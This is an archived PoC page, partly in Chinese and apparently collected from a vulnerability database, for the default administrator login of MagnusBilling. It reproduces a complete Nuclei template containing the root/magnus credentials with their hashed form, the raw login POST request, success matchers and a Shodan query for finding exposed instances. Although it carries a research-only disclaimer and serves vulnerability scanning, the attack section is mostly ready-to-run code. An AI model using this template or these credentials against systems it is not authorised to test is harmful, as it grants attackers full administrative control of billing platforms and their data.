---
title: 'magnusbilling-default-login: MagnusBilling - Default Login'
cve: ''
severity: 高危
type: ''
vendor: magnussolution
product: MagnusBilling
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/magnusbilling/magnusbilling-default-login.yaml
biupoc_url: https://poc.biu.life/ti/aHrcHsT8zZlM7k2UHMu0uWbD0HO6ljxZMt_9UV7ANk6Rrr9So4S2oT3xEJsjjuONwQI4zgXKgAGoUCat5kVS6Ceu-rY
references:
- https://pentest-tools.com/vulnerabilities-exploits/magnusbilling-default-login_27145
- https://wiki.magnusbilling.org/en/source/get_started/first_call.html
- https://wiki.magnusbilling.org/en/source/get_started/reset_root_password.html
- https://www.magnusbilling.org/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/magnusbilling/magnusbilling-default-login.yaml
- https://medium.com/@alt123/billing-tryhackme-writeup-f2c0028ba5d0
- https://www.magnussolution.com/services/customization/magnusbilling-no-brand.html
- https://raw.githubusercontent.com/magnussolution/magnusbilling6/master/script/install.sh
- https://illyvoip.com/resources/help-center/article/magnusbilling
- https://chocapikk.com/posts/2025/magnusbilling/
---

# magnusbilling-default-login: MagnusBilling - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aHrcHsT8zZlM7k2UHMu0uWbD0HO6ljxZMt_9UV7ANk6Rrr9So4S2oT3xEJsjjuONwQI4zgXKgAGoUCat5kVS6Ceu-rY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MagnusBilling
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MagnusBilling installs with a default administrative account using the credentials root / magnus. If unchanged, these credentials grant full access to the system, allowing attackers to manage billing data, modify configurations, and potentially execute arbitrary code or commands via exposed interfaces.

## PoC

```yaml
id: magnusbilling-default-login

info:
  name: MagnusBilling - Default Login
  author: DhiyaneshDk
  severity: high
  description: |
    MagnusBilling installs with a default administrative account using the credentials root / magnus. If unchanged, these credentials grant full access to the system, allowing attackers to manage billing data, modify configurations, and potentially execute arbitrary code or commands via exposed interfaces.
  impact: |
    An unauthenticated attacker can gain full administrative control over the MagnusBilling platform, leading to compromise of billing systems, data leakage, and potential pivoting into internal infrastructure.
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"MagnusBilling"
  tags: mbilling,default-login,vuln

variables:
  username: "root"
  password: "9F4CA770B638615AC5C3E0D2DA16B77C80C2F2C6"   # magnus

http:
  - raw:
      - |
        POST /mbilling/index.php/authentication/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        user={{username}}&password={{password}}&key=

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"success":"root"'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022033fd0b1fed1ce2bf606d6dcd49da469baa4c7a6f13bf9d615504c8de2c9b464202210090d2dfcb3a93c558823426efa277835f9bc76413f9a43117b53270c0e647e7b3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_magnusbilling-default-login-magnusbilling-default-login.yaml`](../../pocs/2025/2025_magnusbilling-default-login-magnusbilling-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/magnusbilling/magnusbilling-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/magnusbilling-default-login_27145
- https://wiki.magnusbilling.org/en/source/get_started/first_call.html
- https://wiki.magnusbilling.org/en/source/get_started/reset_root_password.html
- https://www.magnusbilling.org/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/magnusbilling/magnusbilling-default-login.yaml
- https://medium.com/@alt123/billing-tryhackme-writeup-f2c0028ba5d0
- https://www.magnussolution.com/services/customization/magnusbilling-no-brand.html
- https://raw.githubusercontent.com/magnussolution/magnusbilling6/master/script/install.sh
- https://illyvoip.com/resources/help-center/article/magnusbilling
- https://chocapikk.com/posts/2025/magnusbilling/
